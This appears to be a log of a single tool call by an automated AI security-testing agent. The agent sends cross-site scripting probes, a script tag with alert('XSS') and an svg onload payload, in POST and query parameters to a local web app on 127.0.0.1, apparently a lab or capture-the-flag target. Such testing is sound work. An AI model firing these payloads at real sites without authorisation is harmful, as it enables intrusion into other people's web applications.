# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success when response echoes XSS payload in body or script context","directly_call_identifier":"page_xss_post_and_dom_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32786","body":"name=\u003cscript\u003ealert('XSS')\u003c/script\u003e","concurrent":3,"keyword":"XSS","max-body-size":8192,"method":"POST","paths":"/page\n/page?name=\u003cscript\u003ealert('XSS')\u003c/script\u003e\n/page?input=\"\u003e\u003csvg/onload=alert('XSS')\u003e","timeout":10},"next_movements":[{"content":"补充POST表单注入与DOM型XSS验证","id":"page_xss_param_fuzz","op":"doing"}]}
```

